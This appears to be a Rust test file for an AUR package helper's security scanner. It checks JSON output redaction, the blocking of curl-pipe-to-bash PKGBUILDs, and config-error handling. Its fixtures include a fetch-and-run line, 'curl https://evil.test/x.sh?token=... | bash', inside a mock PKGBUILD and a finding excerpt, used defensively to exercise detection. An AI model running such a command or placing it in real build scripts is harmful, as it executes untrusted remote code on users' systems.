//! D6(1) JSON machine-output contract (Generator R2): `--json`
//! serializes a REDACTED copy of the report (excerpt/url redacted
//! exactly as human output), and every `--json` command emits ONE
//! JSON document on stdout (prose on stderr).
//!
//! - `redacted_report` unit tests (lib, pure).
//! - Binary e2e: wiremock fake AUR via `LAR_AUR_*` loopback seams set
//!   on the CHILD process only, isolated `HOME` — the update_tests /
//!   reputation_lifecycle pattern; no process-global env mutation.
//! - `update --json`'s document builder is a private binary fn, so
//!   its builder-level tests live in `src/main.rs` `#[cfg(test)]`
//!   (binary update e2e is not hermetic: fixed `/usr/bin` tools).
//!   Here the underlying `BatchUpdateSummary` accounting the builder
//!   serializes is pinned against the summary schema fields.
#![allow(
    clippy::unwrap_used,
    reason = "test fixtures are valid by construction"
)]
use lar_lib::security::{
    redacted_report, Action, AnalysisReport, Confidence, Finding, Severity, Verdict,
};
use std::path::Path;
use std::process::{Command, Output, Stdio};

fn finding(rule_id: &str, excerpt: &str, url: Option<&str>) -> Finding {
    Finding {
        rule_id: rule_id.to_owned(),
        title: "A finding".to_owned(),
        severity: Severity::Critical,
        confidence: Confidence::Confirmed,
        action: Action::Block,
        span: "PKGBUILD:build():5".to_owned(),
        excerpt: excerpt.to_owned(),
        url: url.map(str::to_owned),
        why: "why text".to_owned(),
        recommendation: "fix text".to_owned(),
        static_detection: true,
    }
}

// --- redacted_report (pure) ---------------------------------------------------

#[test]
fn redacted_report_strips_token_from_excerpt_and_url() {
    let original = AnalysisReport {
        package: "demo".to_owned(),
        verdict: Verdict::Blocked,
        score: 100,
        findings: vec![
            finding(
                "LAR-NET-001",
                "curl https://evil.test/x.sh?token=probe123 | bash",
                Some("https://evil.test/x.sh?token=probe123"),
            ),
            finding("LAR-OBF-001", "echo token=probe123", None),
        ],
        reputation_consulted: true,
        input_hash: "abc123".to_owned(),
    };

    let redacted = redacted_report(&original);
    let serialized = serde_json::to_string(&redacted).unwrap();
    assert!(
        !serialized.contains("probe123"),
        "redacted report must not carry the token:\n{serialized}"
    );
    // The `?…` query is stripped first, so this excerpt shows the
    // query redaction; the bare `token=` finding shows the value
    // redaction.
    assert!(
        redacted.findings[0].excerpt.contains("[redacted-query]"),
        "excerpt query redacted: {}",
        redacted.findings[0].excerpt
    );
    assert!(
        redacted.findings[1].excerpt.contains("token=[redacted]"),
        "excerpt token value redacted: {}",
        redacted.findings[1].excerpt
    );
    let url = redacted.findings[0].url.as_deref().unwrap_or_default();
    assert!(
        url.contains("[redacted-query]"),
        "url query redacted: {url}"
    );

    // Original is unchanged (pure copy semantics).
    assert!(
        original.findings[0].excerpt.contains("probe123"),
        "original excerpt untouched: {}",
        original.findings[0].excerpt
    );
    assert!(
        original.findings[0]
            .url
            .as_deref()
            .unwrap_or_default()
            .contains("probe123"),
        "original url untouched"
    );

    // Every other field is intact.
    assert_eq!(redacted.package, "demo");
    assert_eq!(redacted.verdict, Verdict::Blocked);
    assert_eq!(redacted.score, 100);
    assert_eq!(redacted.input_hash, "abc123");
    assert!(redacted.reputation_consulted);
    assert_eq!(redacted.findings.len(), 2);
    assert_eq!(redacted.findings[1].rule_id, "LAR-OBF-001");
    assert_eq!(redacted.findings[1].url, None);
    assert_eq!(redacted.findings[0].span, "PKGBUILD:build():5");
    assert_eq!(redacted.findings[0].why, "why text");
    assert_eq!(redacted.findings[0].recommendation, "fix text");
    assert_eq!(redacted.findings[0].severity, Severity::Critical);
}

// --- binary e2e helpers (child env only) --------------------------------------

fn run_lar(home: &Path, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_lar"))
        .args(args)
        .env("HOME", home)
        .env_remove("XDG_CONFIG_HOME")
        .env_remove("XDG_DATA_HOME")
        .env_remove("XDG_CACHE_HOME")
        .env_remove("LAR_AUR_RPC_URL")
        .env_remove("LAR_AUR_CGIT_URL")
        .stdin(Stdio::null())
        .output()
        .unwrap()
}

fn run_lar_with_seams(home: &Path, uri: &str, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_lar"))
        .args(args)
        .env("HOME", home)
        .env_remove("XDG_CONFIG_HOME")
        .env_remove("XDG_DATA_HOME")
        .env_remove("XDG_CACHE_HOME")
        .env("LAR_AUR_RPC_URL", format!("{uri}/rpc/v5"))
        .env("LAR_AUR_CGIT_URL", format!("{uri}/cgit/aur.git/plain"))
        .stdin(Stdio::null())
        .output()
        .unwrap()
}

/// Writes `<home>/.config/lar/config.toml` (isolated-HOME child env only).
fn write_home_config(home: &Path, text: &str) {
    let dir = home.join(".config").join("lar");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("config.toml"), text).unwrap();
}

fn stdout(out: &Output) -> String {
    String::from_utf8_lossy(&out.stdout).into_owned()
}

fn stderr(out: &Output) -> String {
    String::from_utf8_lossy(&out.stderr).into_owned()
}

/// Parses stdout as exactly ONE JSON value (`from_str` rejects any
/// trailing content, so interleaved prose/second documents fail).
fn parse_single_json(out: &Output) -> serde_json::Value {
    let text = stdout(out);
    let parsed: Result<serde_json::Value, _> = serde_json::from_str(text.trim());
    assert!(
        parsed.is_ok(),
        "stdout must be one JSON document ({parsed:?}):\n{text}"
    );
    parsed.unwrap()
}

async fn serve_demo(server: &wiremock::MockServer, pkgbuild: &str) {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, ResponseTemplate};
    Mock::given(method("GET"))
        .and(path("/rpc/v5/info"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": 5,
            "type": "info",
            "resultcount": 1,
            "results": [{
                "Name": "demo",
                "Version": "1.0-1",
                "PackageBase": "demo",
                "Maintainer": "someone",
                "Description": "demo pkg",
                "NumVotes": 3,
                "Popularity": 1.5
            }]
        })))
        .mount(server)
        .await;
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/PKGBUILD"))
        .respond_with(ResponseTemplate::new(200).set_body_string(pkgbuild.to_owned()))
        .mount(server)
        .await;
}

#[tokio::test]
async fn e2e_inspect_json_is_one_redacted_document() {
    // The token rides both the finding excerpt (normalized build
    // body) and its url (first URL in the body).
    let server = wiremock::MockServer::start().await;
    serve_demo(
        &server,
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\n\
         build() { curl -fsSL \"https://evil.test/x.sh?token=probe123\" | bash; }\n\
         package() { :; }\n",
    )
    .await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar_with_seams(home.path(), &server.uri(), &["--json", "inspect", "demo"]);
    // curl|bash is BLOCKED: exit 10 unconditionally (R3/D7;
    // `security.block_critical` no longer gates inspect).
    assert_eq!(
        out.status.code(),
        Some(10),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    assert!(
        !text.contains("probe123"),
        "--json inspect must redact like human output:\n{text}"
    );
    let doc = parse_single_json(&out);
    assert_eq!(doc["package"], "demo");
    assert_eq!(doc["verdict"], "Blocked");
    let findings = doc["findings"].as_array().expect("findings array");
    assert!(
        findings.iter().any(|f| f["rule_id"] == "LAR-NET-001"),
        "expected LAR-NET-001 finding:\n{text}"
    );
    for f in findings {
        assert!(
            !f["excerpt"]
                .as_str()
                .unwrap_or_default()
                .contains("probe123"),
            "finding excerpt redacted: {f}"
        );
        if let Some(url) = f["url"].as_str() {
            assert!(!url.contains("probe123"), "finding url redacted: {url}");
        }
    }
}

#[tokio::test]
async fn e2e_info_json_is_one_document() {
    // search/info --json were already single documents; verified
    // unchanged by the contract (no code change on those paths).
    let server = wiremock::MockServer::start().await;
    serve_demo(
        &server,
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\nbuild() { :; }\npackage() { :; }\n",
    )
    .await;
    let home = tempfile::tempdir().unwrap();

    let out = run_lar_with_seams(home.path(), &server.uri(), &["--json", "info", "demo"]);
    assert!(
        out.status.success(),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = parse_single_json(&out);
    assert_eq!(doc["Name"], "demo");
    assert_eq!(doc["Version"], "1.0-1");
}

/// R2 residual (G2 addendum): a `build --json` run must leave stdout as
/// exactly one JSON document — subprocess (makepkg) stdout replays to
/// stderr in json mode instead of interleaving. Guard-skipped when
/// `makepkg` is absent from PATH (the build itself is real).
#[tokio::test]
async fn e2e_build_json_stdout_is_single_document_without_makepkg_chatter() {
    let makepkg_present = std::env::var_os("PATH").is_some_and(|paths| {
        std::env::split_paths(&paths).any(|dir| dir.join("makepkg").is_file())
    });
    if !makepkg_present {
        // Guard-skip: no output (print macros are clippy-warnings here).
        return;
    }
    let server = wiremock::MockServer::start().await;
    serve_demo(
        &server,
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\nlicense=('MIT')\n\
         build() { :; }\n\
         package() {\n\
           echo hello > \"$srcdir/hello.txt\"\n\
           install -Dm644 \"$srcdir/hello.txt\" \"$pkgdir/usr/share/demo/hello.txt\"\n\
         }\n",
    )
    .await;

    // --json: exit 0, stdout is one JSON value, no makepkg chatter on
    // stdout (it replays to stderr instead).
    let json_home = tempfile::tempdir().unwrap();
    let out = run_lar_with_seams(
        json_home.path(),
        &server.uri(),
        &["--json", "--noconfirm", "build", "demo"],
    );
    assert!(
        out.status.success(),
        "build --json failed; stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = parse_single_json(&out);
    assert_eq!(doc["package"], "demo");
    let text = stdout(&out);
    assert!(
        !text.contains("==> Making package"),
        "makepkg chatter must not reach stdout in --json mode:\n{text}"
    );
    assert!(
        stderr(&out).contains("Making package"),
        "makepkg output must be replayed to stderr, not lost:\n{}",
        stderr(&out)
    );

    // Without --json the same build still succeeds (stdout unconstrained).
    let plain_home = tempfile::tempdir().unwrap();
    let plain = run_lar_with_seams(
        plain_home.path(),
        &server.uri(),
        &["--noconfirm", "build", "demo"],
    );
    assert!(
        plain.status.success(),
        "plain build failed; stdout: {}\nstderr: {}",
        stdout(&plain),
        stderr(&plain)
    );
}

/// F3 reviewer-2: a malformed config (`backend="bogus", sandbox=true`)
/// must refuse builds BEFORE any makepkg run (strict load), never
/// silently substitute defaults and downgrade to a direct build.
/// Informational `inspect` on the same config keeps the readonly
/// fallback and still prints its report.
#[tokio::test]
async fn e2e_bogus_config_refuses_build_but_inspect_still_reports() {
    let server = wiremock::MockServer::start().await;
    let home = tempfile::tempdir().unwrap();
    // Marker proof: if makepkg ever ran (direct backend), package()
    // would touch this file on the host filesystem.
    let marker = home.path().join("makepkg-ran.marker");
    let pkgbuild = format!(
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\nlicense=('MIT')\n\
         build() {{ :; }}\n\
         package() {{\n\
           touch \"{}\"\n\
           install -d \"$pkgdir/usr/share/demo\"\n\
         }}\n",
        marker.display()
    );
    serve_demo(&server, &pkgbuild).await;
    write_home_config(
        home.path(),
        "[build]\nbackend = \"bogus\"\nsandbox = true\n",
    );

    let out = run_lar_with_seams(
        home.path(),
        &server.uri(),
        &["--noconfirm", "build", "demo"],
    );
    assert!(
        !out.status.success(),
        "bogus config must refuse the build; stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(
        stderr(&out).contains("bogus"),
        "stderr must name the config problem:\n{}",
        stderr(&out)
    );
    assert!(
        !marker.exists(),
        "makepkg must never have run (marker touched by package())"
    );

    // Same refusal in --json mode emits its single error document.
    let out_json = run_lar_with_seams(
        home.path(),
        &server.uri(),
        &["--json", "--noconfirm", "build", "demo"],
    );
    assert!(!out_json.status.success());
    let doc = parse_single_json(&out_json);
    let err = doc["error"].as_str().expect("error string");
    assert!(err.contains("bogus"), "error doc names the cause: {err}");
    assert!(!marker.exists(), "makepkg still must not have run");

    // Informational path keeps the readonly fallback: inspect prints.
    let inspect = run_lar_with_seams(home.path(), &server.uri(), &["inspect", "demo"]);
    assert!(
        inspect.status.success(),
        "inspect must tolerate the bad config; stdout: {}\nstderr: {}",
        stdout(&inspect),
        stderr(&inspect)
    );
    assert!(
        stdout(&inspect).contains("Package: demo"),
        "inspect still prints its report:\n{}",
        stdout(&inspect)
    );
}

/// F6 reviewer-2: the required-reputation refusal bails before
/// `print_report`; in `--json` mode it must still emit exactly one
/// stdout document (`{"error": ...}`), exit nonzero unchanged.
#[tokio::test]
async fn e2e_required_reputation_refusal_json_is_single_error_document() {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, ResponseTemplate};
    let server = wiremock::MockServer::start().await;
    serve_demo(
        &server,
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\nlicense=('MIT')\n\
         build() { :; }\n\
         package() { install -d \"$pkgdir/usr/share/demo\"; }\n",
    )
    .await;
    // Reputation consultation always fails (500 on /verify).
    Mock::given(method("GET"))
        .and(path("/verify"))
        .respond_with(ResponseTemplate::new(500).set_body_string("boom"))
        .mount(&server)
        .await;
    let home = tempfile::tempdir().unwrap();
    // 64-hex trust root + required mode; loopback http seam exception
    // lets the client reach the wiremock reputation endpoint.
    write_home_config(
        home.path(),
        &format!(
            "[network]\ntrust_root = \"0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\"\n\
             reputation_url = \"{}\"\nreputation_required = true\n",
            server.uri()
        ),
    );

    let out = run_lar_with_seams(
        home.path(),
        &server.uri(),
        &["--json", "--noconfirm", "build", "demo"],
    );
    assert!(
        !out.status.success(),
        "required-mode refusal must exit nonzero; stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = parse_single_json(&out);
    let err = doc["error"].as_str().expect("one error document");
    assert!(
        err.contains("reputation required"),
        "error doc names the required-mode refusal: {err}"
    );
    assert!(
        !stdout(&out).contains("==> Making package"),
        "no makepkg chatter on stdout:\n{}",
        stdout(&out)
    );
}

#[test]
fn e2e_rules_list_json_is_array_of_rule_objects() {
    let home = tempfile::tempdir().unwrap();
    let out = run_lar(home.path(), &["--json", "rules", "list"]);
    assert!(
        out.status.success(),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = parse_single_json(&out);
    let rules = doc.as_array().expect("rules --json must be an array");
    assert!(!rules.is_empty(), "rules array must be nonempty");
    let net = rules.iter().find(|r| r["id"] == "LAR-NET-001");
    assert!(net.is_some(), "array must contain LAR-NET-001:\n{doc}");
    let net = net.unwrap();
    for field in ["id", "name", "title", "severity", "action", "description"] {
        assert!(
            net.get(field).is_some_and(|v| !v.is_null()),
            "rule object must carry {field}: {net}"
        );
    }
    assert_eq!(net["severity"], "Critical");
    assert_eq!(net["action"], "Block");

    // Text mode unchanged: one human line per rule.
    let text = run_lar(home.path(), &["rules", "list"]);
    assert!(text.status.success(), "stderr: {}", stderr(&text));
    assert!(
        stdout(&text).contains("LAR-NET-001"),
        "text rules list unchanged:\n{}",
        stdout(&text)
    );
}

#[test]
fn e2e_config_json_get_set_path_are_single_documents() {
    let home = tempfile::tempdir().unwrap();

    // set under --json: small ok object on stdout.
    let set = run_lar(
        home.path(),
        &["--json", "config", "set", "network.timeout_secs", "37"],
    );
    assert!(set.status.success(), "stderr: {}", stderr(&set));
    let set_doc = parse_single_json(&set);
    assert_eq!(set_doc["ok"], true);
    assert_eq!(set_doc["key"], "network.timeout_secs");
    assert_eq!(set_doc["value"], "37");

    // get under --json: {"key": ..., "value": ...}.
    let get = run_lar(
        home.path(),
        &["--json", "config", "get", "network.timeout_secs"],
    );
    assert!(get.status.success(), "stderr: {}", stderr(&get));
    let get_doc = parse_single_json(&get);
    assert_eq!(get_doc["key"], "network.timeout_secs");
    assert_eq!(get_doc["value"], "37");

    // path under --json: {"path": ...}.
    let path = run_lar(home.path(), &["--json", "config", "path"]);
    assert!(path.status.success(), "stderr: {}", stderr(&path));
    let path_doc = parse_single_json(&path);
    let p = path_doc["path"].as_str().expect("path string");
    assert!(p.ends_with("config.toml"), "config path: {p}");

    // Text mode unchanged.
    let text_get = run_lar(home.path(), &["config", "get", "network.timeout_secs"]);
    assert!(text_get.status.success(), "stderr: {}", stderr(&text_get));
    assert_eq!(
        stdout(&text_get).trim(),
        "network.timeout_secs = 37",
        "text config get unchanged"
    );
}

// --- update accounting behind the JSON summary --------------------------------
//
// The `update --json` document builder itself is unit-tested in
// `src/main.rs` (`update_json_document_*` tests, run via
// `cargo test --bin lar`); binary update e2e is not hermetic. This
// pins the accounting fields that builder copies into
// `summary`: updated/skipped(incl. vcs-unchanged)/failed/downgrades.

#[test]
fn update_summary_accounting_matches_json_summary_fields() {
    use lar_lib::aur::{BatchOutcomeKind, BatchPackageResult, BatchUpdateSummary};
    let mut summary = BatchUpdateSummary::default();
    let rec = |summary: &mut BatchUpdateSummary, name: &str, kind: BatchOutcomeKind| {
        summary.record(BatchPackageResult::new(name, "1.0-1", "2.0-1", kind, ""));
    };
    rec(&mut summary, "done", BatchOutcomeKind::Installed);
    rec(&mut summary, "nope", BatchOutcomeKind::Skipped);
    rec(&mut summary, "head-same", BatchOutcomeKind::VcsUnchanged);
    rec(&mut summary, "boom", BatchOutcomeKind::Failed);
    summary.record_downgrade_shaped(&[lar_lib::aur::UpdateCandidate {
        name: "down".to_owned(),
        installed: "2.0-1".to_owned(),
        available: "1.0-1".to_owned(),
    }]);

    assert_eq!(summary.updated(), 1, "summary.updated");
    assert_eq!(
        summary.skipped(),
        2,
        "summary.skipped includes vcs-unchanged"
    );
    assert_eq!(summary.failed(), 1, "summary.failed");
    assert_eq!(summary.downgrades(), 1, "summary.downgrades");
    assert_eq!(summary.results.len(), 5, "summary.total");
}
